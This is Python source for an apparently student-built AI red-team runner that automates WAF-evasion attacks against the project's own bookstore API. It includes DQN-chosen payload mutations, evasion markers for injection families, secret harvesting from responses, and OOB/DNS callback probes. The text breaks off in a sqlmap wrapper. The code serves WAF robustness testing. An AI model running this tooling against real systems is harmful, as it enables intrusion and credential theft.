"""PBL6 Offensive AI Red Team CLI Runner.

Task 10.4 (Issue #42): Automated security testing and adversarial robustness
evaluation for the WAF Gateway and Bookie Bookstore API.
Orchestrates OpenAPI reconnaissance surface, Attack Graph planning,
in-house PyTorch DQN evasion agent, and semantic tamper mutations.
"""

from __future__ import annotations

import argparse
import asyncio
import concurrent.futures
import hashlib
import json
import logging
import os
import secrets
import sys
import tempfile
import threading
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Sequence

# Set up paths so attack-lab and repository root can be imported reliably
_RUNNER_DIR = Path(__file__).resolve().parent
_REPO_ROOT = _RUNNER_DIR.parent
for _p in [str(_REPO_ROOT), str(_RUNNER_DIR)]:
    if _p not in sys.path:
        sys.path.insert(0, _p)

try:
    from agent.chain import run_post_exploitation
    from agent.crawler import Crawler
    from agent.evasion import EvasionEngine, suggest_chain
    from agent.exploits import LogicExploitEngine
    from agent.feedback import extract_csrf_token, extract_secrets, is_csrf_failure, redact_secrets, repair_extra_fields
    from agent.oob import DELAY_PAYLOADS, BlindVerifier, DNSCallbackServer, OOBCallbackServer, build_dns_oob_payload
    from agent.pentest_advisor import PentestDQNAdvisor
    from agent.poc_generator import PoCGenerator
    from agent.recon import APIReconAgent
    from agent.store import RunStore, case_key, result_key
    from agent.synthesizer import FALLBACK_TEST_CASES, OpenAPIPayloadSynthesizer
    from agent.tools import (
        AuthSession,
        DispatchResult,
        HttpDispatcher,
        SqlmapApiWrapper,
        build_request_parts,
        confirm_exploitation,
    )
    from environment.actions import ACTIONS
    from environment.pentest_env import encode_pentest_state_64d, get_valid_actions_for_case
except ImportError:
    # Direct fallback imports if executed inside attack-lab directory
    from .agent.chain import run_post_exploitation  # type: ignore
    from .agent.crawler import Crawler  # type: ignore
    from .agent.evasion import EvasionEngine, suggest_chain  # type: ignore
    from .agent.exploits import LogicExploitEngine  # type: ignore
    from .agent.feedback import (  # type: ignore
        extract_csrf_token,
        extract_secrets,
        is_csrf_failure,
        redact_secrets,
        repair_extra_fields,
    )
    from .agent.oob import (  # type: ignore
        DELAY_PAYLOADS,
        BlindVerifier,
        DNSCallbackServer,
        OOBCallbackServer,
        build_dns_oob_payload,
    )
    from .agent.pentest_advisor import PentestDQNAdvisor  # type: ignore
    from .agent.poc_generator import PoCGenerator  # type: ignore
    from .agent.recon import APIReconAgent  # type: ignore
    from .agent.store import RunStore, case_key, result_key  # type: ignore
    from .agent.synthesizer import FALLBACK_TEST_CASES, OpenAPIPayloadSynthesizer  # type: ignore
    from .agent.tools import (  # type: ignore
        AuthSession,
        DispatchResult,
        HttpDispatcher,
        SqlmapApiWrapper,
        build_request_parts,
        confirm_exploitation,
    )
    from .environment.actions import ACTIONS  # type: ignore
    from .environment.pentest_env import (  # type: ignore
        encode_pentest_state_64d,
        get_valid_actions_for_case,
    )

logger = logging.getLogger("attack_lab.runner")

# =============================================================================
# 1. Target Vulnerability Test Cases & Attack Surface Mapping
# =============================================================================

DEFAULT_TEST_CASES: list[dict[str, Any]] = list(FALLBACK_TEST_CASES[:5])

CAMPAIGN_MAP: dict[str, set[str]] = {
    "sqli": {"sqli", "sql_injection", "auth_bypass"},
    "xss": {"xss"},
    "traversal": {"traversal", "path_traversal"},
    "cmd": {"cmd", "command_injection"},
    "ssrf": {"ssrf"},
    "bola": {"bola", "bola_idor"},
    "mass_assignment": {"mass_assignment"},
    "data_exposure": {"data_exposure", "excessive_data_exposure"},
    "ssti": {"ssti"},
    "xxe": {"xxe"},
    "upload": {"upload", "file_upload"},
    "brute": {"brute", "brute_force"},
    "all": {
        "sqli",
        "xss",
        "traversal",
        "cmd",
        "ssrf",
        "bola",
        "mass_assignment",
        "data_exposure",
        "ssti",
        "xxe",
        "upload",
        "brute",
        "sql_injection",
        "auth_bypass",
        "path_traversal",
        "command_injection",
        "bola_idor",
        "excessive_data_exposure",
        "file_upload",
        "brute_force",
    },
}


# =============================================================================
# 2. PyTorch DQN Evasion Advisor Integration
# =============================================================================

class DQNEvasionAdvisor:
    """Advises mutation actions using the in-house PyTorch DQN model (evasion_agent.pt)."""

    def __init__(self, model_path: str | Path) -> None:
        self.model_path = Path(model_path)
        self.available = False
        self.network: Any = None
        self.action_ids: list[str] = []
        self._load()

    def _verify_checkpoint_sha256(self) -> bool:
        """Fail-closed SHA-256 verification before torch.load (RED-PBL6-002 / CWE-502)."""
        meta_path = self.model_path.with_name(f"{self.model_path.stem}_metadata.json")
        if not meta_path.exists():
            logger.error("DQN metadata file missing (%s) — refusing unverified checkpoint.", meta_path)
            return False
        try:
            meta = json.loads(meta_path.read_text(encoding="utf-8"))
            expected = str(meta.get("sha256_hash", "")).strip().lower()
            if not expected or len(expected) != 64:
                logger.error("DQN metadata missing valid sha256_hash — refusing unverified checkpoint.")
                return False
            actual = hashlib.sha256(self.model_path.read_bytes()).hexdigest().lower()
            if actual != expected:
                logger.critical(
                    "DQN checkpoint SHA-256 mismatch! expected=%s actual=%s",
                    expected[:16],
                    actual[:16],
                )
                return False
            return True
        except Exception as exc:
            logger.error("Failed verifying DQN checkpoint SHA-256: %s", exc)
            return False

    def _load(self) -> None:
        if not self.model_path.exists():
            logger.debug("DQN model checkpoint not found at %s", self.model_path)
            return
        if not self._verify_checkpoint_sha256():
            self.available = False
            return
        try:
            import torch
            import torch.nn as nn

            checkpoint = torch.load(self.model_path, map_location="cpu", weights_only=True)
            state_dim = checkpoint.get("state_dim", 40)
            action_dim = checkpoint.get("action_dim", 14)
            self.action_ids = checkpoint.get("action_ids", [a.action_id for a in ACTIONS])

            class _DQNNet(nn.Module):
                def __init__(self, s_dim: int, a_dim: int) -> None:
                    super().__init__()
                    self.fc = nn.Sequential(
                        nn.Linear(s_dim, 128),
                        nn.ReLU(),
                        nn.Linear(128, 128),
                        nn.ReLU(),
                        nn.Linear(128, a_dim),
                    )

                def forward(self, x: torch.Tensor) -> torch.Tensor:
                    return self.fc(x)

            net = _DQNNet(state_dim, action_dim)
            if "online_state_dict" in checkpoint:
                net.load_state_dict(checkpoint["online_state_dict"])
            net.eval()
            self.network = net
            self.available = True
            logger.info("DQN Evasion Model loaded successfully from %s", self.model_path)
        except Exception as exc:
            logger.warning("Could not load DQN model from %s: %s", self.model_path, exc)
            self.available = False

    def recommend_action(
        self,
        features: Sequence[float],
        available_action_ids: Sequence[str],
    ) -> str | None:
        """Select best action according to Q(s, a) with action masking."""
        if not self.available or self.network is None:
            return None
        try:
            import numpy as np
            import torch

            with torch.no_grad():
                feat_tensor = torch.tensor(features, dtype=torch.float32).unsqueeze(0)
                q_vals = self.network(feat_tensor).squeeze(0).numpy()

                masked_q = np.full(len(self.action_ids), -1e9, dtype=np.float32)
                for idx, act_id in enumerate(self.action_ids):
                    if act_id in available_action_ids:
                        masked_q[idx] = q_vals[idx]

                if not any(act_id in available_action_ids for act_id in self.action_ids):
                    # Fix4 #28: no overlap between the model's actions and
                    # the offered set — argmax over all -1e9 would return an
                    # action OUTSIDE the offered set. Fall back to an action
                    # inside the offered set instead; never return one
                    # outside it.
                    avail = list(available_action_ids)
                    return avail[0] if avail else None

                best_idx = int(np.argmax(masked_q))
                return self.action_ids[best_idx]
        except Exception as exc:
            logger.debug("DQN action inference error: %s", exc)
            return None


# =============================================================================
# 3. Dry-Run Dispatcher (Simulated WAF Responses for Offline Verification)
# =============================================================================

class DryRunDispatcher:
    """Deterministic simulation of WAF Gateway responses for offline dry-run testing."""

    def __init__(self, mode: str = "ai_agent") -> None:
        self.mode = mode
        self.call_count = 0

    def dispatch(
        self,
        method: str,
        path: str,
        params: dict[str, Any] | None = None,
        json_data: dict[str, Any] | None = None,
        data: Any = None,
        headers: dict[str, str] | None = None,
        bypass_detection_keywords: list[str] | None = None,
        files: dict[str, Any] | None = None,
        content: Any = None,
    ) -> DispatchResult:
        self.call_count += 1

        payload = ""
        if files:
            # Multipart upload: payload là tên file đính kèm.
            first = next(iter(files.values()), None)
            if isinstance(first, (tuple, list)) and first:
                payload = str(first[0])
            elif first is not None:
                payload = str(first)
        if not payload and params:
            payload = str(next(iter(params.values()), ""))
        elif not payload and json_data:
            for key in ["q", "username", "comment", "file", "host"]:
                if key in json_data:
                    payload = str(json_data[key])
                    break
            if not payload:
                payload = str(next(iter(json_data.values()), ""))
        if not payload and content:
            # Body thô (vd XML): payload là toàn bộ body.
            payload = str(content)

        is_mutated = any(
            marker in payload
            for marker in [
                "/**/",
                "%25",
                "BETWEEN",
                "/*!50000",
                "img src=x",
                "onerror=",
                "&#x",
                "....//",
                "....\\\\",
                "\\",
                "${IFS}",
                "''",
                "<sCr",
                "confirm(",
                "1e0",
                "9e0",
                "CHAR(",
                "CHR(",
                "\\u00",
                "<svg><animate",
                "<math>",
                "onbegin=",
                "$@",
                "/???/",
                "%c0%af",
                "%5c",
                "$nin",
                "safe_item&",
                "__DUP_JSON_KEY__",
            ]
        )

        if self.mode == "replay":
            status_code = 403
            threat_score = 92.0
            is_blocked = True
            waf_action = "BLOCKED"
            waf_decision = "BLOCK"
            confirmed_bypass = False
            body = json.dumps({
                "detail": "Forbidden: Request blocked by WAF Rule Engine",
                "threat_score": 92.0,
                "attack_type": "INJECTION",
            })
        elif self.mode == "live":
            if is_mutated:
                status_code = 200
                threat_score = 22.0
                is_blocked = False
                waf_action = "MONITOR"
                waf_decision = "ALLOW"
                confirmed_bypass = True
                body = json.dumps({"status": "success", "results": [{"id": 1, "data": "simulated"}]})
            else:
                status_code = 403
                threat_score = 88.0
                is_blocked = True
                waf_action = "BLOCKED"
                waf_decision = "BLOCK"
                confirmed_bypass = False
                body = json.dumps({"detail": "Forbidden by WAF", "threat_score": 88.0})
        else:
            if is_mutated:
                status_code = 200
                threat_score = 24.5
                is_blocked = False
                waf_action = "MONITOR"
                waf_decision = "ALLOW"
                confirmed_bypass = True
                body = json.dumps({
                    "status": "success",
                    "message": "Query processed successfully",
                    "data": [{"id": 1, "title": "Book Title", "author": "Attacker"}],
                })
            else:
                status_code = 403
                threat_score = 94.0
                is_blocked = True
                waf_action = "BLOCKED"
                waf_decision = "BLOCK"
                confirmed_bypass = False
                body = json.dumps({
                    "detail": "Forbidden: High threat payload detected by WAF",
                    "threat_score": 94.0,
                    "attack_type": "INJECTION",
                })

        return DispatchResult(
            status_code=status_code,
            response_body=body,
            latency_ms=12.5,
            is_blocked=is_blocked,
            waf_action=waf_action,
            waf_decision=waf_decision,
            waf_threat_score=threat_score,
            waf_ml_type="SIMULATED",
            blocked_reason="WAF rule triggered" if is_blocked else None,
            confirmed_bypass=confirmed_bypass,
        )

    def close(self) -> None:
        pass


# =============================================================================
# 4. Campaign Orchestrator & Execution Engine
# =============================================================================

def filter_test_cases(campaign: str, test_cases: list[dict[str, Any]] | None = None) -> list[dict[str, Any]]:
    pool = test_cases if test_cases is not None else DEFAULT_TEST_CASES
    norm_campaign = campaign.lower()
    if norm_campaign == "all":
        return list(pool)

    valid_campaigns = CAMPAIGN_MAP.get(norm_campaign, {norm_campaign})
    filtered = [
        tc for tc in pool
        if tc.get("campaign", "").lower() in valid_campaigns
        or tc.get("family", "").lower() in valid_campaigns
    ]
    return filtered


def _request_parts_for_payload(
    case: dict[str, Any],
    payload: str,
    technique: str | None = None,
) -> tuple[str, dict[str, Any] | None, dict[str, Any] | None, dict[str, Any] | None, dict[str, Any] | None, str | None, dict[str, str] | None]:
    """Delegates HTTP payload packing to shared agent.tools.build_request_parts (A-28)."""
    _, target_path, params, json_data, form_data, files, content, headers = build_request_parts(case, payload, technique=technique)
    return target_path, params, json_data, form_data, files, content, headers


def _save_poc_files(
    method: str,
    target_path: str,
    payload: str,
    param_name: str,
    request_type: str,
    extra_fields: dict[str, Any],
    family: str,
    dispatcher: Any,
    upload_content: str | None = None,
) -> list[str]:
    """Lưu cặp PoC (.py httpx + .sh curl) cho một payload bypass đã xác nhận.

    Bỏ qua trong pytest và với DryRunDispatcher (không có HTTP thật).
    Trả về danh sách file đã lưu (rỗng nếu bỏ qua/lỗi).
    """
    if os.environ.get("PYTEST_CURRENT_TEST") or isinstance(dispatcher, DryRunDispatcher):
        return []
    base = str(getattr(dispatcher, "base_url", "http://localhost:8000")).rstrip("/")
    prefix = str(getattr(dispatcher, "proxy_prefix", "") or "").strip("/")
    norm_path = target_path.lstrip("/")
    full_target_url = f"{base}/{prefix}/{norm_path}" if prefix else f"{base}/{norm_path}"
    python_script = PoCGenerator.generate_python_script(
        method=method,
        url=full_target_url,
        payload=payload,
        param_name=param_name,
        request_type=request_type,
        extra_fields=extra_fields,
        upload_content=upload_content,
    )
    curl_command = PoCGenerator.generate_curl_command(
        method=method,
        url=full_target_url,
        payload=payload,
        param_name=param_name,
        request_type=request_type,
        extra_fields=extra_fields,
        upload_content=upload_content,
    )
    artifacts_dir = _RUNNER_DIR / "artifacts"
    stamp = int(datetime.now(timezone.utc).timestamp())
    # Hậu tố ngẫu nhiên: cùng family có nhiều bypass trong cùng 1 giây sẽ
    # ghi đè lẫn nhau nếu chỉ dùng timestamp (giây nguyên).
    suffix = secrets.token_hex(3)
    try:
        artifacts_dir.mkdir(parents=True, exist_ok=True)
        py_filename = artifacts_dir / f"poc_{family.lower()}_{stamp}_{suffix}.py"
        sh_filename = artifacts_dir / f"poc_{family.lower()}_{stamp}_{suffix}.sh"
        py_filename.write_text(python_script, encoding="utf-8")
        sh_filename.write_text(curl_command + "\n", encoding="utf-8")
        logger.info("Saved reproduction script to: %s and %s", py_filename, sh_filename)
        return [str(py_filename), str(sh_filename)]
    except Exception as e:
        logger.warning("Failed to write reproduction script: %s", e)
        return []


def _locked_recommend(
    advisor: Any,
    lock: threading.Lock,
    state: Any,
    specs: Any,
    session_bias: dict[str, float] | None = None,
) -> tuple[Any, Any]:
    """advisor.recommend dưới lock (chạy song song: tránh race trên advisor/session_bias)."""
    with lock:
        return advisor.recommend(state, specs, top_k=5, session_bias=session_bias)


def _fetch_csrf_field(dispatcher: Any, endpoint: str) -> tuple[str, str] | None:
    """GET trang form bằng client dùng chung (giữ cookie phiên) rồi trích
    CSRF hidden token. Trả None khi dispatcher không có client thật
    (dry-run/test giả) hoặc trang không có token."""
    client = getattr(dispatcher, "client", None)
    base_url = getattr(dispatcher, "base_url", None)
    if client is None or not base_url:
        return None
    prefix = str(getattr(dispatcher, "proxy_prefix", "") or "").strip("/")
    norm = str(endpoint).lstrip("/")
    url = f"{str(base_url).rstrip('/')}/{prefix}/{norm}" if prefix else f"{str(base_url).rstrip('/')}/{norm}"
    try:
        resp = client.request("GET", url, timeout=getattr(dispatcher, "timeout", 5.0))
    except Exception as exc:
        logger.debug("CSRF fetch failed for %s: %s", url, exc)
        return None
    return extract_csrf_token(getattr(resp, "text", "") or "")


def execute_endpoint_test(
    case: dict[str, Any],
    dispatcher: Any,
    engine: EvasionEngine,
    advisor: PentestDQNAdvisor | DQNEvasionAdvisor | None,
    mode: str,
    max_rounds: int,
    chain_mode: str = "auto",
    chain_length: int = 3,
    blind_verifier: BlindVerifier | None = None,
    oob_server: OOBCallbackServer | None = None,
    oob_timeout: float = 5.0,
    advisor_lock: threading.Lock | None = None,
    dns_server: DNSCallbackServer | None = None,
    session_bias: dict[str, float] | None = None,
) -> dict[str, Any]:
    endpoint = case["endpoint"]
    method = case["method"].upper()
    family = case["family"]
    param_name = case["param_name"]
    request_type = case.get("request_type", "query")
    baseline_payload = case["baseline_payload"]
    extra_fields = case.get("extra_fields", {})
    bypass_keywords = case.get("bypass_keywords", [])
    # Bản sao mutable của case: vòng phản hồi lỗi vá extra_fields tại chỗ
    # (thêm field thiếu, gắn CSRF token) mà không sửa case gốc dùng chung.
    case = dict(case)
    case["extra_fields"] = dict(extra_fields)
    extra_fields = case["extra_fields"]
    repairs_left = 3
    csrf_retried = False
    repaired_fields_all: list[str] = []
    harvested_secrets: dict[str, Any] = {}
    response_preview = ""

    rounds_telemetry: list[dict[str, Any]] = []
    used_techniques: list[str] = []
    tried_action_ids: set[str] = set()
    current_action: str | None = None
    current_payload = baseline_payload
    current_technique = "baseline_probe"
    bypassed = False
    final_threat_score: float | None = None
    poc_files: list[str] = []
    chain_attempted = False
    consecutive_blocks = 0
    case_confirmed = False

    effective_rounds = 1 if mode == "replay" else max_rounds

    # Form POST trên web thật (Django...) luôn cần CSRF hidden token;
    # lấy trước vòng đầu thay vì ăn 403 rồi mới biết.
    if (
        mode != "replay"
        and request_type == "form"
        and method in ("POST", "PUT", "PATCH")
        and not any(k.lower() in ("csrfmiddlewaretoken", "_csrf", "csrf_token") for k in extra_fields)
    ):
        csrf_field = _fetch_csrf_field(dispatcher, endpoint)
        if csrf_field:
            extra_fields[csrf_field[0]] = csrf_field[1]
            repaired_fields_all.append(csrf_field[0])

    attempt = 1
    while attempt <= effective_rounds:
        target_path, params, json_data, form_data, files, content, req_headers = _request_parts_for_payload(case, current_payload, technique=current_technique)

        try:
            dispatch_res = dispatcher.dispatch(
                method=method,
                path=target_path,
                params=params,
                json_data=json_data,
                data=form_data,
                content=content,
                headers=req_headers,
                bypass_detection_keywords=bypass_keywords,
                files=files,
            )
        except Exception as exc:
            logger.warning("Target dispatch error on %s %s: %s", method, endpoint, exc)
            dispatch_res = DispatchResult(
                status_code=0,
                response_body="",
                latency_ms=0.0,
                is_blocked=False,
                error_message=str(exc),
            )

        final_threat_score = dispatch_res.waf_threat_score
        # Xác nhận khai thác bằng bằng chứng trong response (phản chiếu
        # canary XSS, nội dung file thật, output lệnh thật). `bypassed` vẫn
        # giữ nghĩa cũ (payload vượt WAF) để không đổi luồng chain/break;
        # `confirmed` là tín hiệu riêng, mạnh hơn, ghi vào report.
        # Chỉ xác nhận trên 2xx không bị chặn: response 403 của WAF echo
        # lại payload KHÔNG phải khai thác thành công.
        round_confirmed = (
            confirm_exploitation(
                family,
                current_payload,
                dispatch_res.response_body,
                status_code=dispatch_res.status_code,
                content_type=dispatch_res.headers.get("content-type"),
            )
            if 200 <= dispatch_res.status_code < 300 and not dispatch_res.is_blocked
            else False
        )
        case_confirmed = case_confirmed or round_confirmed
        round_info = {
            "round": len(rounds_telemetry) + 1,
            "technique": current_technique,
            "payload": current_payload,
            "status_code": dispatch_res.status_code,
            "is_blocked": dispatch_res.is_blocked,
            "waf_action": dispatch_res.waf_action or ("ERROR" if dispatch_res.status_code == 0 else "UNKNOWN"),
            "threat_score": dispatch_res.waf_threat_score,
            "latency_ms": dispatch_res.latency_ms,
            "confirmed_bypass": dispatch_res.confirmed_bypass,
            "exploitation_confirmed": round_confirmed,
            "error_message": dispatch_res.error_message,
            "user_agent": getattr(dispatch_res, "user_agent", None),
        }
        rounds_telemetry.append(round_info)
        used_techniques.append(current_technique)

        if mode == "ai_agent" and attempt > 1 and current_action and isinstance(advisor, PentestDQNAdvisor):
            reward = 0.0
            if 200 <= dispatch_res.status_code < 300 and not dispatch_res.is_blocked:
                reward = 0.5
            elif dispatch_res.is_blocked or dispatch_res.status_code in (403, 429):
                reward = -0.25
            if reward != 0.0:
                if advisor_lock is not None:
                    with advisor_lock:
                        advisor.record_feedback(current_action, reward, session_bias=session_bias)
                else:
                    advisor.record_feedback(current_action, reward, session_bias=session_bias)

        if dispatch_res.confirmed_bypass or (200 <= dispatch_res.status_code < 300 and not dispatch_res.is_blocked):
            bypassed = True
            harvested_secrets = extract_secrets(dispatch_res.response_body)
            response_preview = (dispatch_res.response_body or "")[:2000]
            poc_files = _save_poc_files(
                method=method,
                target_path=target_path,
                payload=current_payload,
                param_name=param_name,
                request_type=request_type,
                extra_fields=extra_fields,
                family=family,
                dispatcher=dispatcher,
                upload_content=case.get("upload_content"),
            )
            break

        if dispatch_res.status_code == 0:
            break

        # Ponytail #17(d): a dead endpoint/method (404/405) will never answer
        # differently — stop instead of burning all remaining rounds on it.
        if dispatch_res.status_code in (404, 405):
            break

        # Vòng phản hồi lỗi: 400/422 = request chưa hợp lệ (thiếu/sai
        # field), không phải WAF chặn. Đọc message lỗi, vá field rồi
        # thử lại CÙNG payload — đột biến payload lúc này vô nghĩa vì
        # payload chưa tới được logic đích. Không tính vào vòng né WAF.
        if (
            mode != "replay"
            and dispatch_res.status_code in (400, 422)
            and not dispatch_res.is_blocked
            and repairs_left > 0
        ):
            new_fields, repaired = repair_extra_fields(
                extra_fields, dispatch_res.response_body, exclude_field=param_name
            )
            if repaired:
                repairs_left -= 1
                extra_fields.clear()
                extra_fields.update(new_fields)
                repaired_fields_all.extend(repaired)
                current_technique = f"error_repair:{','.join(repaired)}"
                continue

        # 403 do CSRF của app đích (không phải WAF): lấy token từ trang
        # form rồi thử lại một lần với token gắn vào body.
        if (
            mode != "replay"
            and not csrf_retried
            and is_csrf_failure(dispatch_res.status_code, dispatch_res.response_body)
        ):
            csrf_retried = True
            csrf_field = _fetch_csrf_field(dispatcher, endpoint)
            if csrf_field:
                extra_fields[csrf_field[0]] = csrf_field[1]
                repaired_fields_all.append(csrf_field[0])
                current_technique = f"csrf_token_injected:{csrf_field[0]}"
                continue

        if dispatch_res.is_blocked:
            consecutive_blocks += 1
        else:
            consecutive_blocks = 0

        # Ponytail #17(d): mutate (retry with a mutated payload) not only
        # when blocked, but also on 400/422 — a malformed-payload rejection
        # is exactly what a mutation may fix.
        if (dispatch_res.is_blocked or dispatch_res.status_code in (400, 422)) and attempt < effective_rounds:
            selected_tech: str | None = None
            chain = (
                suggest_chain(family, chain_length)
                if chain_mode == "auto" and not chain_attempted
                else []
            )
            unused_singles = [t for t in engine.get_available_techniques(family) if t not in used_techniques]
            should_chain = bool(chain and (consecutive_blocks >= 2 or not unused_singles))

            if mode == "ai_agent" and advisor and advisor.available and not should_chain:
                try:
                    available_techniques = engine.get_available_techniques(family)
                    unused_techs = [t for t in available_techniques if t not in used_techniques]
                    if unused_techs and isinstance(advisor, PentestDQNAdvisor):
                        valid_specs = [
                            s
                            for s in get_valid_actions_for_case(
                                family=family,
                                phase="evasion",
                                tried_action_ids=tried_action_ids,
                                consecutive_blocks=consecutive_blocks,
                                can_pivot=False,
                            )
                            if s.transformation in unused_techs
                        ]
                        if valid_specs:
                            wire_score = (
                                float(dispatch_res.waf_threat_score)
                                if dispatch_res.waf_threat_score is not None
                                else 0.0
                            )
                            state_64 = encode_pentest_state_64d(
                                phase="evasion",
                                family=family,
                                method=method,
                                request_type=request_type,
                                attempt_num=attempt,
                                max_attempts=effective_rounds,
                                last_status=dispatch_res.status_code,
                                rule_score=wire_score,
                                threat_score=wire_score,
                                consecutive_blocks=consecutive_blocks,
                                available_actions=valid_specs,
                            )
                            best_spec, _ = (
                                advisor.recommend(state_64, valid_specs, top_k=5, session_bias=session_bias)
                                if advisor_lock is None
                                else _locked_recommend(advisor, advisor_lock, state_64, valid_specs, session_bias=session_bias)
                            )
                            if best_spec.transformation in available_techniques:
                                selected_tech = best_spec.transformation
                                current_action = best_spec.action_id
                                tried_action_ids.add(best_spec.action_id)
                except Exception:
                    selected_tech = None
            if should_chain:
                current_payload, current_technique = engine.mutate_chained(
                    payload=baseline_payload,
                    family=family,
                    techniques=chain,
                )
                current_action = None
                chain_attempted = True
            else:
                current_payload, current_technique = engine.mutate(
                    payload=baseline_payload,
                    family=family,
                    technique=selected_tech,
                    used_techniques=used_techniques,
                )
        attempt += 1

    # -- Kiểm chứng mù / ngoại băng (chỉ khi chưa bypass ở vòng chính) --------
    last_status_code = rounds_telemetry[-1]["status_code"] if rounds_telemetry else 0
    endpoint_reachable = last_status_code not in (0, 404, 405)
    blind_verification: dict[str, Any] | None = None
    if (
        blind_verifier is not None
        and not bypassed
        and endpoint_reachable
        and family.upper() in DELAY_PAYLOADS
        and not isinstance(dispatcher, DryRunDispatcher)
    ):
        def _measure(payload: str | None) -> float:
            # Baseline (payload is None) phải là request LÀNH, không phải
            # payload tấn công gốc: payload gốc bị WAF chặn ngay (~1ms) nên
            # mốc baseline_ms sẽ thấp giả tạo. Khớp với web_ui.
            benign_payload = "1" if request_type == "path" else "clean_baseline_probe"
            probe_payload = benign_payload if payload is None else payload
            t_path, t_params, t_json, t_form, t_files, t_content, t_headers = _request_parts_for_payload(case, probe_payload)
            res = dispatcher.dispatch(
                method=method,
                path=t_path,
                params=t_params,
                json_data=t_json,
                data=t_form,
                content=t_content,
                headers=t_headers,
                bypass_detection_keywords=bypass_keywords,
                files=t_files,
            )
            return float(getattr(res, "latency_ms", 0.0) or 0.0)

        try:
            blind_verification = blind_verifier.verify(family, _measure)
            if blind_verification.get("confirmed"):
                bypassed = True
                case_confirmed = True
                last_attempts = blind_verification.get("attempts") or []
                if last_attempts:
                    win_payload = last_attempts[-1]["payload"]
                    current_technique = f"blind_time_based:{win_payload[:40]}"
                    current_payload = win_payload
                    win_path, _, _, _, _, _, _ = _request_parts_for_payload(case, win_payload)
                    poc_files = _save_poc_files(
                        method=method,
                        target_path=win_path,
                        payload=win_payload,
                        param_name=param_name,
                        request_type=request_type,
                        extra_fields=extra_fields,
                        family=family,
                        dispatcher=dispatcher,
                        upload_content=case.get("upload_content"),
                    )
        except Exception as exc:
            logger.warning("Blind verification failed on %s: %s", endpoint, exc)

    oob_result: dict[str, Any] | None = None
    if (
        oob_server is not None
        and not bypassed
        and endpoint_reachable
        and family.upper() == "SSRF"
        and not isinstance(dispatcher, DryRunDispatcher)
    ):
        token = oob_server.new_token("ssrf")
        callback = oob_server.callback_url(token)
        try:
            t_path, t_params, t_json, t_form, t_files, t_content, t_headers = _request_parts_for_payload(case, callback)
            dispatcher.dispatch(
                method=method,
                path=t_path,
                params=t_params,
                json_data=t_json,
                data=t_form,
                content=t_content,
                headers=t_headers,
                bypass_detection_keywords=bypass_keywords,
                files=t_files,
            )
            hits = oob_server.wait_for_hit(token, timeout=oob_timeout)
            oob_result = {"token": token, "callback_url": callback, "hit": bool(hits), "hits": hits}
            if hits:
                bypassed = True
                case_confirmed = True
                current_technique = "oob_callback_hit"
                current_payload = callback
                oob_path, _, _, _, _, _, _ = _request_parts_for_payload(case, callback)
                poc_files = _save_poc_files(
                    method=method,
                    target_path=oob_path,
                    payload=callback,
                    param_name=param_name,
                    request_type=request_type,
                    extra_fields=extra_fields,
                    family=family,
                    dispatcher=dispatcher,
                    upload_content=case.get("upload_content"),
                )
        except Exception as exc:
            logger.warning("OOB probe failed on %s: %s", endpoint, exc)
            oob_result = {"token": token, "callback_url": callback, "hit": False, "error": str(exc)}

    # DNS OOB: khi target chỉ phân giải tên miền (SSRF/XXE trigger lookup)
    # mà không fetch HTTP. Cần domain có NS trỏ về listener (xem
    # DNSCallbackServer); không có hạ tầng đó thì probe này không hit được.
    dns_result: dict[str, Any] | None = None
    if (
        dns_server is not None
        and not bypassed
        and endpoint_reachable
        and family.upper() in ("SSRF", "XXE")
        and not isinstance(dispatcher, DryRunDispatcher)
    ):
        dns_token = dns_server.new_token(family.lower())
        dns_name = dns_server.dns_name(dns_token)
        dns_payload = build_dns_oob_payload(family, dns_name)
        try:
            t_path, t_params, t_json, t_form, t_files, t_content, t_headers = _request_parts_for_payload(case, dns_payload)
            dispatcher.dispatch(
                method=method,
                path=t_path,
                params=t_params,
                json_data=t_json,
                data=t_form,
                content=t_content,
                headers=t_headers,
                bypass_detection_keywords=bypass_keywords,
                files=t_files,
            )
            dns_hits = dns_server.wait_for_hit(dns_token, timeout=oob_timeout)
            dns_result = {"token": dns_token, "dns_name": dns_name, "payload": dns_payload, "hit": bool(dns_hits), "hits": dns_hits}
            if dns_hits:
                bypassed = True
                case_confirmed = True
                current_technique = "dns_oob_hit"
                current_payload = dns_payload
        except Exception as exc:
            logger.warning("DNS OOB probe failed on %s: %s", endpoint, exc)
            dns_result = {"token": dns_token, "dns_name": dns_name, "payload": dns_payload, "hit": False, "error": str(exc)}

    return {
        "endpoint": endpoint,
        "method": method,
        "family": family,
        "target_param": param_name,
        "success": bypassed,
        "exploitation_confirmed": case_confirmed,
        "total_rounds": len(rounds_telemetry),
        "winning_technique": current_technique if bypassed else None,
        "baseline_payload": baseline_payload,
        "final_payload": current_payload,
        "final_threat_score": final_threat_score,
        "rounds": rounds_telemetry,
        "poc_files": poc_files,
        "blind_verification": blind_verification,
        "oob": oob_result,
        "dns_oob": dns_result,
        "repaired_fields": repaired_fields_all,
        "final_extra_fields": dict(extra_fields),
        # Token thô chỉ sống trong bộ nhớ: pha nối chuỗi dùng xong sẽ che
        # trước khi report ghi ra đĩa (xem agent/chain.py).
        "harvested_secrets": harvested_secrets,
        "response_preview": response_preview,
    }


# Giá trị lành dùng khi dựng URL cho sqlmap: sqlmap tự thử injection trên
# URL sạch; đưa payload tấn công sẵn vào URL sẽ kích hoạt WAF / làm nhiễu
# kết quả scan (xem run_sqlmap_scans).
_SQLMAP_BENIGN_VALUE = "1"


def run_sqlmap_scans(
    cases: list[dict[str, Any]],
    target: str,
    proxy_prefix: str = "/api/proxy",
    api_url: str = "http://127.0.0.1:8775",
    max_cases: int = 3,
    timeout_s: float = 60.0,
    wrapper_cls: Any = None,
    sqlmap_user: str | None = None,
    sqlmap_password: str | None = None,
    auth_session: AuthSession | None = None,
    cookies: Any = None,
) -> list[dict[str, Any]]:
    """Chạy sqlmap (qua sqlmapapi daemon) cho tối đa max_cases case SQLi.

    Mỗi case được dựng thành URL đầy đủ (qua WAF proxy) kèm giá trị lành
    "1" rồi gửi cho sqlmapapi scan; poll trạng thái tới khi "terminated" hoặc hết
    timeout, lấy findings + log rồi xóa task. Khi daemon không chạy (create_task
    trả None) thì trả về 1 entry lỗi và KHÔNG làm fail campaign — sqlmap là
    công cụ bổ trợ tùy chọn, cần chạy `sqlmapapi -s` trước.

    auth_session/cookies (tùy chọn): header Authorization + Cookie phiên
    đăng nhập được truyền sang sqlmap qua options["headers"] để sqlmap quét
    được endpoint cần xác thực; không có thì scan ẩn danh như trước.
    """
    import time as _time
    import urllib.parse as _urlparse

